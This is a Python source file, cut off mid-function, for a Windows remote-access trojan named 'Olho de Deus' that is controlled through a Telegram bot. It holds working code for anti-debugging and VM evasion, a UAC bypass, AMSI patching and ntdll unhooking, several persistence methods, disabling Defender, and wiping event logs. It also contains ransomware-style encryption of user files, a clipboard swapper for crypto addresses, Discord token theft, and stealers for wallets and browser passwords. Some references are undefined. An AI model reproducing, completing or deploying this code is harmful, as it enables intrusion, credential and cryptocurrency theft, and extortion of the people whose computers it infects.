# -*- coding: utf-8 -*-
"""
██████╗ ██╗     ██╗  ██╗ ██████╗     ██████╗ ███████╗    ██████╗ ███████╗██╗   ██╗███████╗
██╔═══██╗██║     ██║  ██║██╔═══██╗    ██╔══██╗██╔════╝    ██╔══██╗██╔════╝██║   ██║██╔════╝
██║   ██║██║     ███████║██║   ██║    ██║  ██║█████╗      ██║  ██║█████╗  ██║   ██║███████╗
██║   ██║██║     ██╔══██║██║   ██║    ██║  ██║██╔══╝      ██║  ██║██╔══╝  ██║   ██║╚════██║
╚██████╔╝███████╗██║  ██║╚██████╔╝    ██████╔╝███████╗    ██████╔╝███████╗╚██████╔╝███████║
 ╚═════╝ ╚══════╝╚═╝  ╚═╝ ╚═════╝     ╚═════╝ ╚══════╝    ╚═════╝ ╚══════╝ ╚═════╝ ╚══════╝
"""
import os, sys, subprocess, threading, time, ctypes, shutil, random, base64, json, hashlib, tempfile, io, re, zipfile, logging, struct, asyncio, uuid, socket, webbrowser, platform, sqlite3, winreg, win32api, win32con, win32security
from pathlib import Path
from datetime import datetime
from typing import Optional, List, Dict, Tuple, Any
import urllib.request
import urllib.error

# ================= ANTI-ANÁLISE IMEDIATA (HIPER‑MELHORADA) =================
# Debugger detection
if ctypes.windll.kernel32.IsDebuggerPresent():
    sys.exit(0)
# Check Remote Debugger
if ctypes.windll.kernel32.CheckRemoteDebuggerPresent(ctypes.windll.kernel32.GetCurrentProcess(), ctypes.byref(ctypes.c_bool())):
    sys.exit(0)

def is_vm() -> bool:
    """Verifica se está rodando dentro de uma máquina virtual usando múltiplos métodos."""
    # MAC address
    try:
        mac = hex(uuid.getnode())
        vm_macs = ['0x525400', '0x080027', '0x000569', '0x001c25', '0x005056', '0x001C42', '0x00163E']
        if any(v in mac for v in vm_macs):
            return True
    except:
        pass

    # Processos de VM
    try:
        import psutil
        vm_procs = ['vboxservice', 'vboxtray', 'vmtoolsd', 'vmwaretray', 'vmsrvc', 'xenservice', 'qemu-ga']
        for p in psutil.process_iter(['name']):
            if p.info['name'] and p.info['name'].lower() in vm_procs:
                return True
    except:
        pass

    # Registros de VM
    vm_reg_keys = [
        r"HARDWARE\DEVICEMAP\Scsi\Scsi Port 0\Scsi Bus 0\Target Id 0\Logical Unit Id 0",
        r"SYSTEM\ControlSet001\Services\Disk\Enum",
        r"HARDWARE\Description\System"
    ]
    try:
        for key_path in vm_reg_keys:
            try:
                key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, key_path)
                value, _ = winreg.QueryValueEx(key, "Identifier")
                winreg.CloseKey(key)
                if any(vm_str in value.lower() for vm_str in ['vmware', 'vbox', 'qemu', 'xen', 'virtual']):
                    return True
            except:
                pass
    except:
        pass

    # CPUID hypervisor bit
    try:
        cpuid = ctypes.cdll.kernel32.IsProcessorFeaturePresent(0x40000000)
        if cpuid != 0:
            return True
    except:
        pass

    return False

# ⚠️ Em laboratório controlado, descomente a linha abaixo para ativar detecção de VM
# if is_vm(): sys.exit(0)

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

if not is_admin():
    ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, " ".join(sys.argv), None, 1)
    sys.exit(0)

# ================= WATCHDOG (GARANTE QUE O PROCESSO NÃO MORRA) =================
def watchdog():
    my_pid = os.getpid()
    while True:
        try:
            import psutil
            if not psutil.pid_exists(my_pid):
                if getattr(sys, 'frozen', False):
                    subprocess.Popen([sys.executable], creationflags=subprocess.CREATE_NO_WINDOW)
                else:
                    subprocess.Popen([sys.executable, __file__], creationflags=subprocess.CREATE_NO_WINDOW)
                break
        except:
            pass
        time.sleep(2)

threading.Thread(target=watchdog, daemon=True).start()

# ================= IMPORTS PRINCIPAIS (APÓS ELEVAÇÃO DE PRIVILÉGIOS) =================
from tkinter import Tk, Canvas, Label, Button, Entry, messagebox, Frame
from PIL import Image, ImageTk, ImageDraw, ImageFont
import mss
import psutil
try:
    import winsound
except:
    winsound = None

# Telegram
try:
    from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, InputFile
    from telegram.ext import Application, CommandHandler, CallbackQueryHandler, MessageHandler, filters, ContextTypes
except ImportError:
    raise ImportError("python-telegram-bot não instalado. Instale com 'pip install python-telegram-bot'")

# Criptografia
try:
    from cryptography.fernet import Fernet
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
except ImportError:
    raise ImportError("cryptography não instalado. Instale com 'pip install cryptography'")

# Áudio / Webcam
try:
    import pyaudio, wave
    AUDIO_AVAILABLE = True
except:
    AUDIO_AVAILABLE = False
try:
    import cv2, numpy as np
    CV2_AVAILABLE = True
except:
    CV2_AVAILABLE = False

# Keyboard (keylogger, troll)
try:
    import keyboard
    KEYBOARD_AVAILABLE = True
except:
    KEYBOARD_AVAILABLE = False

# Clipboard
try:
    import pyperclip
    CLIPBOARD_AVAILABLE = True
except:
    CLIPBOARD_AVAILABLE = False

# ================= CONFIGURAÇÕES GLOBAIS =================
TOKEN = "7742120244:AAGXLh9C_Q-I8FRtkNPFuFqAJIPXFegCVUc"   # Token do bot
ADMIN_ID = 7694564020                                       # Seu ID do Telegram
PC_NAME = os.environ.get('COMPUTERNAME', socket.gethostname())
CRYPTO_PASSWORD = "RYUSSO2391JNFD888AN88JNS8DFJENWF9NFAS9DFSDENFSDBF9SAUDHF"  # Senha mestra

# Arquivos de estado
STATE_FILE = Path(tempfile.gettempdir()) / "bot_state.json"
LOOP_STATE_FILE = Path(tempfile.gettempdir()) / "loop_state.json"
CRYPTO_LOG = Path(tempfile.gettempdir()) / "encrypted_files.log"
WALLPAPER_FILE = Path(tempfile.gettempdir()) / "wallpaper.jpg"
SCREEN_RECORDINGS_DIR = Path.home() / "Desktop" / "gravacoes"
TOPIC_MAP_FILE = Path(tempfile.gettempdir()) / "topic_map.json"
GROUP_ID = -3903318557  # ID do supergrupo com tópicos (negativo)

# ================= BYPASS AMSI (DUAS TÉCNICAS) =================
def bypass_amsi():
    # Técnica 1: Patch AmsiScanBuffer
    try:
        amsi = ctypes.windll.amsi
        amsi.AmsiScanBuffer.restype = ctypes.c_uint
        patch = b'\xB8\x57\x00\x07\x80\xC3'  # mov eax, 0x80070057; ret
        addr = ctypes.cast(amsi.AmsiScanBuffer, ctypes.c_void_p).value
        old = ctypes.c_uint(0)
        ctypes.windll.kernel32.VirtualProtect(addr, len(patch), 0x40, ctypes.byref(old))
        ctypes.memmove(addr, patch, len(patch))
        ctypes.windll.kernel32.VirtualProtect(addr, len(patch), old, ctypes.byref(old))
    except:
        pass
    # Técnica 2: AmsiInitialize + AmsiOpenSession bypass via registry
    try:
        key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows Script\Settings")
        winreg.SetValueEx(key, "AmsiEnable", 0, winreg.REG_DWORD, 0)
        winreg.CloseKey(key)
    except:
        pass

# ================= UNHOOKING NTDLL (COM BACKUP DO ARQUIVO EM DISCO) =================
def unhook_ntdll():
    try:
        ntdll = ctypes.WinDLL("ntdll")
        handle = ctypes.windll.kernel32.GetModuleHandleW("ntdll.dll")
        with open(r"C:\Windows\System32\ntdll.dll", "rb") as f:
            raw = f.read()
        # Seção .text geralmente começa em offset 0x1000
        text_section = raw[0x1000:0x100000]
        ctypes.memmove(handle + 0x1000, text_section, len(text_section))
    except:
        pass

# ================= UAC BYPASS VIA FODHELPER (WINDOWS 10) =================
def uac_bypass_fodhelper():
    """Cria chave de registro para fodhelper.exe e executa o nosso payload como admin (se já não for)."""
    if is_admin():
        return
    try:
        reg_path = r"Software\Classes\ms-settings\Shell\open\command"
        key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, reg_path)
        cmd = f'"{sys.executable}"'
        winreg.SetValueEx(key, "", 0, winreg.REG_SZ, cmd)
        winreg.SetValueEx(key, "DelegateExecute", 0, winreg.REG_SZ, "")
        winreg.CloseKey(key)
        subprocess.Popen("fodhelper.exe", shell=True)
        time.sleep(3)
        # Limpeza
        winreg.DeleteKey(winreg.HKEY_CURRENT_USER, r"Software\Classes\ms-settings")
        os._exit(0)
    except:
        pass

# ================= MUTEX (EVITA MÚLTIPLAS INSTÂNCIAS) =================
mutex = win32event.CreateMutex(None, False, "Global\\OlhoDeDeus")
if win32api.GetLastError() == winerror.ERROR_ALREADY_EXISTS:
    sys.exit(0)

# ================= LOGGING =================
logger = logging.getLogger("OLHODEDEUS")
logger.setLevel(logging.DEBUG)
ch = logging.StreamHandler()
ch.setFormatter(logging.Formatter("%(asctime)s [%(levelname)s] %(message)s"))
logger.addHandler(ch)

# ================= PERSISTÊNCIA COMPLETA (COM NOVOS MÉTODOS) =================
class AutoPersistence:
    @staticmethod
    def install():
        # Registro (Run)
        try:
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(key, "OlhoDeDeus", 0, winreg.REG_SZ, sys.executable)
            winreg.CloseKey(key)
        except:
            pass

        # Tarefa agendada (executa como SYSTEM)
        subprocess.run(f'schtasks /create /tn "OlhoDeDeus" /tr "{sys.executable}" /sc onlogon /rl highest /f', shell=True, capture_output=True)

        # WMI event subscription (já estava, mantido)
        wmi_script = f"""
$Filter = Set-WmiInstance -Class __EventFilter -Namespace "root\\subscription" -Arguments @{{
Name = "OlhoDeDeusFilter";
EventNameSpace = "root\\cimv2";
QueryLanguage = "WQL";
Query = "SELECT * FROM __InstanceCreationEvent WITHIN 10 WHERE TargetInstance ISA 'Win32_LogonSession'"
}}
$Consumer = Set-WmiInstance -Class LogFileEventConsumer -Namespace "root\\subscription" -Arguments @{{
Name = "OlhoDeDeusConsumer";
Filename = "C:\\Windows\\Temp\\od_log.txt";
Text = "%TEMP%\\{os.path.basename(sys.argv[0])}"
}}
Set-WmiInstance -Class __FilterToConsumerBinding -Namespace "root\\subscription" -Arguments @{{
Filter = $Filter;
Consumer = $Consumer
}}
"""
        subprocess.run(["powershell", "-Command", wmi_script], capture_output=True)

        # Serviço (opcional)
        try:
            import win32serviceutil, win32service
            class Sv(win32serviceutil.ServiceFramework):
                _svc_name_ = "OlhoDeDeus"
                def SvcDoRun(self): os.system(f'"{sys.executable}"')
            win32serviceutil.InstallService(None, "OlhoDeDeus", "Olho de Deus", startType=win32service.SERVICE_AUTO_START)
        except:
            pass

        # COM hijacking (exemplo: TaskScheduler)
        try:
            clsid = "{0F87369F-A4E5-4CFC-BD3E-73E6154572DD}"  # TaskScheduler
            key_path = f"Software\\Classes\\CLSID\\{clsid}\\LocalServer32"
            key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, key_path)
            winreg.SetValueEx(key, "", 0, winreg.REG_SZ, sys.executable)
            winreg.CloseKey(key)
        except:
            pass

    @staticmethod
    def uninstall():
        try:
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.DeleteValue(key, "OlhoDeDeus")
            winreg.CloseKey(key)
        except:
            pass
        subprocess.run('schtasks /delete /tn "OlhoDeDeus" /f', shell=True, capture_output=True)
        subprocess.run('sc stop OlhoDeDeus', shell=True)
        subprocess.run('sc delete OlhoDeDeus', shell=True)

# ================= SERVIÇO DE DESABILITAÇÃO DO DEFENDER =================
def disable_defender():
    """Desabilita o Windows Defender via registro e PowerShell."""
    try:
        subprocess.run("powershell Set-MpPreference -DisableRealtimeMonitoring $true", shell=True, capture_output=True)
    except:
        pass
    # Registro
    try:
        paths = [
            (r"SOFTWARE\Policies\Microsoft\Windows Defender", "DisableAntiSpyware", 1),
            (r"SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection", "DisableRealtimeMonitoring", 1),
            (r"SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection", "DisableBehaviorMonitoring", 1),
            (r"SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection", "DisableOnAccessProtection", 1),
        ]
        for p, name, val in paths:
            key = winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE, p)
            winreg.SetValueEx(key, name, 0, winreg.REG_DWORD, val)
            winreg.CloseKey(key)
    except:
        pass

# ================= LIMPEZA DE LOGS DO WINDOWS =================
def clear_event_logs():
    """Apaga os logs de Segurança, Sistema e Aplicativo."""
    logs = ["Security", "System", "Application"]
    for log in logs:
        subprocess.run(f'wevtutil cl "{log}"', shell=True, capture_output=True)

# ================= ESTADO GLOBAL (SALVO EM JSON) =================
class BotState:
    def __init__(self):
        self.active_functions = {}
        self._load_state()

    def _load_state(self):
        if STATE_FILE.exists():
            try:
                data = json.loads(STATE_FILE.read_text())
                self.active_functions = data.get("functions", {})
            except:
                pass

    def save_state(self):
        STATE_FILE.write_text(json.dumps({"functions": self.active_functions}, indent=2))

    def get_active_list(self) -> List[str]:
        return [name for name, active in self.active_functions.items() if active]

    def deactivate_all(self):
        for key in list(self.active_functions.keys()):
            self.active_functions[key] = False
        self.save_state()

    # Atalhos para funções individuais
    @property
    def telapreta_active(self): return self.active_functions.get("telapreta", False)
    @telapreta_active.setter
    def telapreta_active(self, val): self.active_functions["telapreta"] = val; self.save_state()

    @property
    def mouse_invertido(self): return self.active_functions.get("doido_mouse", False)
    @mouse_invertido.setter
    def mouse_invertido(self, val): self.active_functions["doido_mouse"] = val; self.save_state()

    @property
    def mouse_gigante(self): return self.active_functions.get("mousebig", False)
    @mouse_gigante.setter
    def mouse_gigante(self, val): self.active_functions["mousebig"] = val; self.save_state()

    @property
    def teclado_doido(self): return self.active_functions.get("doido", False)
    @teclado_doido.setter
    def teclado_doido(self, val): self.active_functions["doido"] = val; self.save_state()

    @property
    def wallpaper_persistente(self): return self.active_functions.get("wallpaper_persistente", False)
    @wallpaper_persistente.setter
    def wallpaper_persistente(self, val): self.active_functions["wallpaper_persistente"] = val; self.save_state()

    @property
    def bloqueio_ativo(self): return self.active_functions.get("bloqueio", False)
    @bloqueio_ativo.setter
    def bloqueio_ativo(self, val): self.active_functions["bloqueio"] = val; self.save_state()

    @property
    def tela_girada(self): return self.active_functions.get("rotate", False)
    @tela_girada.setter
    def tela_girada(self, val): self.active_functions["rotate"] = val; self.save_state()

    @property
    def teclas_bloqueadas(self): return self.active_functions.get("bloquear_teclas", False)
    @teclas_bloqueadas.setter
    def teclas_bloqueadas(self, val): self.active_functions["bloquear_teclas"] = val; self.save_state()

    @property
    def teclado_troll_active(self): return self.active_functions.get("teclado_troll", False)
    @teclado_troll_active.setter
    def teclado_troll_active(self, val): self.active_functions["teclado_troll"] = val; self.save_state()

    @property
    def usb_disabled(self): return self.active_functions.get("desabilitar_usb", False)
    @usb_disabled.setter
    def usb_disabled(self, val): self.active_functions["desabilitar_usb"] = val; self.save_state()

    @property
    def monitor_off(self): return self.active_functions.get("monitor_off", False)
    @monitor_off.setter
    def monitor_off(self, val): self.active_functions["monitor_off"] = val; self.save_state()

    @property
    def derreter_active(self): return self.active_functions.get("derreter", False)
    @derreter_active.setter
    def derreter_active(self, val): self.active_functions["derreter"] = val; self.save_state()

    @property
    def matrix_active(self): return self.active_functions.get("matrix", False)
    @matrix_active.setter
    def matrix_active(self, val): self.active_functions["matrix"] = val; self.save_state()

    @property
    def glitch_active(self): return self.active_functions.get("glitch", False)
    @glitch_active.setter
    def glitch_active(self, val): self.active_functions["glitch"] = val; self.save_state()

    @property
    def keylogger_active(self): return self.active_functions.get("keylogger", False)
    @keylogger_active.setter
    def keylogger_active(self, val): self.active_functions["keylogger"] = val; self.save_state()

    @property
    def mouse_blocked(self): return self.active_functions.get("bloquear_mouse", False)
    @mouse_blocked.setter
    def mouse_blocked(self, val): self.active_functions["bloquear_mouse"] = val; self.save_state()

    @property
    def clipboard_monitor_active(self): return self.active_functions.get("clipboard_monitor", False)
    @clipboard_monitor_active.setter
    def clipboard_monitor_active(self, val): self.active_functions["clipboard_monitor"] = val; self.save_state()

    @property
    def fake_update_active(self): return self.active_functions.get("fake_update", False)
    @fake_update_active.setter
    def fake_update_active(self, val): self.active_functions["fake_update"] = val; self.save_state()

    @property
    def bsod_active(self): return self.active_functions.get("bsod", False)
    @bsod_active.setter
    def bsod_active(self, val): self.active_functions["bsod"] = val; self.save_state()

    @property
    def ransomware_active(self): return self.active_functions.get("ransomware", False)
    @ransomware_active.setter
    def ransomware_active(self, val): self.active_functions["ransomware"] = val; self.save_state()

    @property
    def defender_disabled(self): return self.active_functions.get("defender_disabled", False)
    @defender_disabled.setter
    def defender_disabled(self, val): self.active_functions["defender_disabled"] = val; self.save_state()

    @property
    def logs_cleared(self): return self.active_functions.get("logs_cleared", False)
    @logs_cleared.setter
    def logs_cleared(self, val): self.active_functions["logs_cleared"] = val; self.save_state()

state = BotState()

# ================= GERENCIADOR DE LOOP (REATIVA APÓS REBOOT) =================
class LoopManager:
    @staticmethod
    def is_active() -> bool:
        if LOOP_STATE_FILE.exists():
            try:
                return json.loads(LOOP_STATE_FILE.read_text()).get("loop", False)
            except:
                pass
        return False

    @staticmethod
    def set_active(active: bool):
        LOOP_STATE_FILE.write_text(json.dumps({"loop": active}))

    @staticmethod
    def clear():
        if LOOP_STATE_FILE.exists():
            LOOP_STATE_FILE.unlink()

# ================= SERVIÇOS DE CRIPTOGRAFIA (SIMULAÇÃO DE RANSOMWARE COM AES) =================
FORBIDDEN_DIRS = [r"C:\Windows", r"C:\Program Files", r"C:\Program Files (x86)",
                  r"C:\System Volume Information", r"$Recycle.Bin", r"C:\Boot",
                  r"C:\Windows.old", r"C:\Recovery", r"C:\ProgramData"]
ALLOWED_EXTENSIONS = {".txt", ".docx", ".xlsx", ".pdf", ".csv", ".log", ".json", ".xml",
                      ".rtf", ".odt", ".ppt", ".pptx", ".jpg", ".jpeg", ".png", ".bmp",
                      ".gif", ".mp3", ".mp4", ".avi", ".mov", ".zip", ".rar", ".7z"}
MAX_FILE_SIZE = 50 * 1024 * 1024

class CryptoService:
    def __init__(self, password: str):
        key = base64.urlsafe_b64encode(hashlib.sha256(password.encode()).digest())
        self.cipher = Fernet(key)

    def is_safe_path(self, path: Path) -> bool:
        path_str = str(path.resolve())
        for forbidden in FORBIDDEN_DIRS:
            if path_str.startswith(forbidden):
                return False
        return True

    def encrypt_dir(self, directory: Path, log_path: Path) -> int:
        if not directory.exists():
            raise FileNotFoundError(f"Diretório {directory} não existe.")
        if not self.is_safe_path(directory):
            raise PermissionError(f"Diretório protegido do sistema: {directory}")
        files = []
        for ext in ALLOWED_EXTENSIONS:
            files.extend(directory.rglob(f"*{ext}"))
        count = 0
        encrypted_list = []
        for fp in files:
            if not self.is_safe_path(fp) or fp.stat().st_size > MAX_FILE_SIZE:
                continue
            try:
                data = fp.read_bytes()
                fp.write_bytes(self.cipher.encrypt(data))
                encrypted_list.append(str(fp))
                count += 1
            except Exception as e:
                logger.error(f"Erro criptografando {fp}: {e}")
        log_path.write_text("\n".join(encrypted_list))
        return count

    def decrypt_all(self, log_path: Path) -> int:
        if not log_path.exists():
            raise FileNotFoundError("Log de criptografia não encontrado.")
        files = [Path(line.strip()) for line in log_path.read_text().splitlines() if line.strip()]
        count = 0
        for fp in files:
            if not fp.exists():
                continue
            try:
                data = fp.read_bytes()
                fp.write_bytes(self.cipher.decrypt(data))
                count += 1
            except Exception as e:
                logger.error(f"Erro descriptografando {fp}: {e}")
        log_path.unlink(missing_ok=True)
        return count

# ================= CLIPBOARD CRYPTO ADDRESS REPLACER (CLIPPER) =================
class CryptoAddressSwapper:
    REPLACE_MAP = {
        # Bitcoin (exemplo, substituir pelo seu endereço)
        "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa": "1RUSSO18XXXXXXXXXXXXXXXXXXXXXXXX",
        "3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy": "3RUSSOXXXXXXXXXXXXXXXXXXXXXXXXX",
        # Ethereum
        "0x32Be343B94f860124dC4fEe278FDCBD38C102D88": "0xRUSSOXXXXXXXXXXXXXXXXXXXXXXXX",
    }
    @staticmethod
    def start_monitor():
        if not CLIPBOARD_AVAILABLE:
            return
        def _swap():
            last = ""
            while True:
                try:
                    text = pyperclip.paste()
                    if text != last:
                        for original, fake in CryptoAddressSwapper.REPLACE_MAP.items():
                            if original in text:
                                new_text = text.replace(original, fake)
                                pyperclip.copy(new_text)
                                logger.info("Endereço de criptomoeda trocado no clipboard.")
                                last = new_text
                                break
                            else:
                                last = text
                except:
                    pass
                time.sleep(0.5)
        threading.Thread(target=_swap, daemon=True).start()

# ================= DISCORD TOKEN STEALER (BÁSICO) =================
def steal_discord_token() -> Optional[str]:
    """Tenta encontrar token do Discord nos armazenamentos locais."""
    try:
        appdata = os.getenv("LOCALAPPDATA")
        paths = [
            Path(appdata) / "Discord" / "Local Storage" / "leveldb",
            Path(appdata) / "discordptb" / "Local Storage" / "leveldb",
            Path(appdata) / "discordcanary" / "Local Storage" / "leveldb",
        ]
        tokens = []
        for ldb_path in paths:
            if not ldb_path.exists():
                continue
            for file in ldb_path.glob("*.ldb"):
                try:
                    with open(file, "r", errors="ignore") as f:
                        content = f.read()
                    found = re.findall(r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}", content)
                    tokens.extend(found)
                except:
                    pass
            for file in ldb_path.glob("*.log"):
                try:
                    with open(file, "r", errors="ignore") as f:
                        content = f.read()
                    found = re.findall(r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}", content)
                    tokens.extend(found)
                except:
                    pass
        if tokens:
            # Remove duplicatas
            tokens = list(set(tokens))
            # Valida o token via API para ver se é válido (cuidado, pode chamar a API)
            for token in tokens:
                try:
                    req = urllib.request.Request("https://discord.com/api/v9/users/@me", headers={"Authorization": token})
                    resp = urllib.request.urlopen(req, timeout=3)
                    if resp.getcode() == 200:
                        return token
                except:
                    pass
        return None
    except:
        return None

# ================= BSOD REALISTA (TELA AZUL COM QR CODE E REINÍCIO) =================
class RealisticBSODService:
    def __init__(self):
        self._root = None
        self._running = False

    def start(self):
        if self._running:
            return
        self._running = True
        threading.Thread(target=self._run, daemon=True).start()

    def _run(self):
        self._root = Tk()
        self._root.attributes('-fullscreen', True, '-topmost', True)
        self._root.overrideredirect(True)
        self._root.configure(bg='#0a7fad')  # Azul do Windows 10 BSOD

        # Texto de erro
        Label(
            self._root,
            text="Seu PC teve um problema e precisa reiniciar.\nEstamos coletando algumas informações sobre o erro e depois reiniciaremos para você.",
            bg='#0a7fad', fg='white', font=("Segoe UI", 12), wraplength=600, justify='center'
        ).place(relx=0.5, rely=0.15, anchor='center')

        # Código de erro e QR code falso
        error_code = f"STOP CODE: {random.choice(['CRITICAL_PROCESS_DIED','WHEA_UNCORRECTABLE_ERROR','MEMORY_MANAGEMENT','KERNEL_SECURITY_CHECK_FAILURE'])}"
        Label(self._root, text=error_code, bg='#0a7fad', fg='white', font=("Segoe UI", 14, "bold")).place(relx=0.5, rely=0.25, anchor='center')

        # Desenhar um QR code falso (para dar um ar de profissionalismo)
        canvas = Canvas(self._root, width=100, height=100, bg='#0a7fad', highlightthickness=0)
        canvas.place(relx=0.5, rely=0.4, anchor='center')
        # QR code básico: quadrados randômicos
        for x in range(0, 100, 10):
            for y in range(0, 100, 10):
                if random.random() > 0.6:
                    canvas.create_rectangle(x, y, x+10, y+10, fill='black', outline='')

        Label(
            self._root,
            text="Para mais informações, visite:\nhttps://www.windows.com/stopcode",
            bg='#0a7fad', fg='white', font=("Segoe UI", 9)
        ).place(relx=0.5, rely=0.55, anchor='center')

        # Percentual falso de coleta
        percent_var = tk.StringVar(value="0% completo")
        Label(self._root, textvariable=percent_var, bg='#0a7fad', fg='white', font=("Segoe UI", 10)).place(relx=0.5, rely=0.65, anchor='center')

        # Reinício forçado após 30 segundos
        Label(self._root, text="Reiniciando em 30 segundos...", bg='#0a7fad', fg='white', font=("Segoe UI", 9)).place(relx=0.5, rely=0.75, anchor='center')

        def update_percent(p=0):
            if not self._running:
                self._root.destroy()
                return
            p += random.randint(1, 5)
            if p > 100:
                p = 100
            percent_var.set(f"{p}% completo")
            if p < 100:
                self._root.after(random.randint(500, 1500), update_percent, p)
            else:
                # força reboot após BSOD "completo"
                self._root.after(5000, self._reboot)
        update_percent()
        self._root.mainloop()

    def _reboot(self):
        os.system("shutdown /r /t 0")

    def stop(self):
        self._running = False
        if self._root:
            self._root.after(0, self._root.destroy)

# ================= SERVIÇO DE ROUBO DE CARTEIRAS E EXTENSÕES =================
class WalletStealer:
    BROWSER_EXT_IDS = {
        "MetaMask": ["nkbihfbeogaeaoehlefnkodbefgpgknn", "ejbalbakoplchlghecdalmeeeajnimhm"],
        "Ronin": ["fnjhmkhhmkbjkkabndcnnogagogbneec", "kjmoohlgokccodicjjjefebfomlbljgfhk"],
        "Yoroi": ["ffnbelfdoeiohenkjibnmadjiehjhajb", "akoaibnepcedcpiljimaniagbempcb"],
        "Phantom": ["bfnaelmomeimhlpmgjnjophhpkkoljpa"],
        "Coinbase Wallet": ["hnfanknocfeofbddgcijnmhnfnkdnaad"],
        "Exodus": [],
        "Temple": ["oookjlbkiijinhmpnjffcofjonbfbgaoc"],
        "Maiar DeFi": ["dngmlblcodofbopdpceaadgfbccggfjfnm"],
        "Liquidity": ["kpfoqkelmapcoipemfendmdcghngeigmn"],
        "BoltX": ["aodkkagnadcbo6pfpgfjnjeongemjbjca"],
        "Authenticator": ["ocglkpebbinalbgmbachknglpdipeoio"],
    }
    WALLET_DESKTOP_PATHS = [
        ("%APPDATA%\\Bitcoin\\wallet.dat", "Bitcoin Core"),
        ("%APPDATA%\\Electrum\\wallets", "Electrum"),
        ("%APPDATA%\\Exodus\\exodus.wallet", "Exodus"),
        ("%APPDATA%\\Jaxx\\Local Storage", "Jaxx"),
        ("%APPDATA%\\com.liberty.jaxx\\IndexedDB", "Jaxx Liberty"),
        ("%APPDATA%\\Coinomi\\Coinomi\\wallets", "Coinomi"),
        ("%APPDATA%\\Guarda\\Local Storage", "Guarda"),
        ("%APPDATA%\\AimBTC\\wallets", "AimBTC"),
        ("%APPDATA%\\Binance\\Local Storage", "Binance Chain Wallet"),
        ("%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Local Extension Settings", "Chrome Exts"),
        ("%LOCALAPPDATA%\\Microsoft\\Edge\\User Data\\Default\\Local Extension Settings", "Edge Exts"),
        ("%LOCALAPPDATA%\\BraveSoftware\\Brave-Browser\\User Data\\Default\\Local Extension Settings", "Brave Exts"),
        ("%LOCALAPPDATA%\\Opera Software\\Opera Stable\\Local Extension Settings", "Opera Exts"),
        ("%LOCALAPPDATA%\\Vivaldi\\User Data\\Default\\Local Extension Settings", "Vivaldi Exts"),
    ]
    @staticmethod
    def expand_path(path: str) -> Path:
        return Path(os.path.expandvars(path))
    @staticmethod
    def find_extension_folders() -> Dict[str, List[Path]]:
        result = {}
        for raw_path, label in WalletStealer.WALLET_DESKTOP_PATHS:
            if "Extension Settings" in label:
                base = WalletStealer.expand_path(raw_path)
                if base.exists():
                    for child in base.iterdir():
                        if child.is_dir():
                            for wallet_name, ids in WalletStealer.BROWSER_EXT_IDS.items():
                                if child.name in ids:
                                    if wallet_name not in result: result[wallet_name] = []
                                    result[wallet_name].append(child)
        return result
    @staticmethod
    def find_desktop_wallets() -> List[Tuple[str, Path]]:
        found = []
        for raw_path, label in WalletStealer.WALLET_DESKTOP_PATHS:
            if "Extension Settings" in label: continue
            path = WalletStealer.expand_path(raw_path)
            if path.exists():
                if path.is_dir():
                    for f in path.rglob("*"):
                        if f.is_file(): found.append((label, f))
                else: found.append((label, path))
        return found
    @staticmethod
    def steal_all(output_zip: Path) -> Dict[str, List[str]]:
        summary = {"wallets": [], "extensions": {}}
        collected_files = []
        for label, filepath in WalletStealer.find_desktop_wallets():
            if filepath.is_file():
                collected_files.append(filepath)
                summary["wallets"].append(str(filepath))
        ext_dirs = WalletStealer.find_extension_folders()
        for wallet_name, dirs in ext_dirs.items():
            for d in dirs:
                for f in d.rglob("*"):
                    if f.is_file():
                        collected_files.append(f)
                        summary["extensions"].setdefault(wallet_name, []).append(str(f))
        with zipfile.ZipFile(output_zip, 'w', zipfile.ZIP_DEFLATED) as zf:
            for f in collected_files:
                zf.write(f, arcname=str(f.relative_to(f.anchor)))
        return summary

# ================= SERVIÇO DE ROUBO DE SENHAS DE NAVEGADORES =================
class BrowserStealer:
    BROWSERS = {
        "Chrome": os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data"),
        "Edge": os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Edge\User Data"),
        "Brave": os.path.expandvars(r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data"),
        "Opera": os.path.expandvars(r"%APPDATA%\Opera Software\Opera Stable"),
        "Vivaldi": os.path.expandvars(r"%LOCALAPPDATA%\Vivaldi\User Data"),
    }

    class DATA_BLOB(ctypes.Structure):
        _fields_ = [("cbData", ctypes.c_ulong), ("pbData", ctypes.c_void_p)]

    @staticmethod
    def _crypt_unprotect(encrypted: bytes) -> Optional[bytes]:
        try:
            datain = BrowserStealer.DATA_BLOB(len(encrypted), ctypes.cast(ctypes.create_string_buffer(encrypted, len(encrypted)), ctypes.c_void_p))
            dataout = BrowserStealer.DATA_BLOB()
            if ctypes.windll.crypt32.CryptUnprotectData(ctypes.byref(datain), None, None, None, None, 0, ctypes.byref(dataout)):
                result = ctypes.string_at(dataout.pbData, dataout.cbData)
                ctypes.windll.kernel32.LocalFree(dataout.pbData)
                return result
        except:
            pass
        return None

    @staticmethod
    def get_master_key(browser_path: str) -> Optional[bytes]:
        local_state = Path(browser_path) / "Local State"
        if not local_state.exists():
            return None
        try:
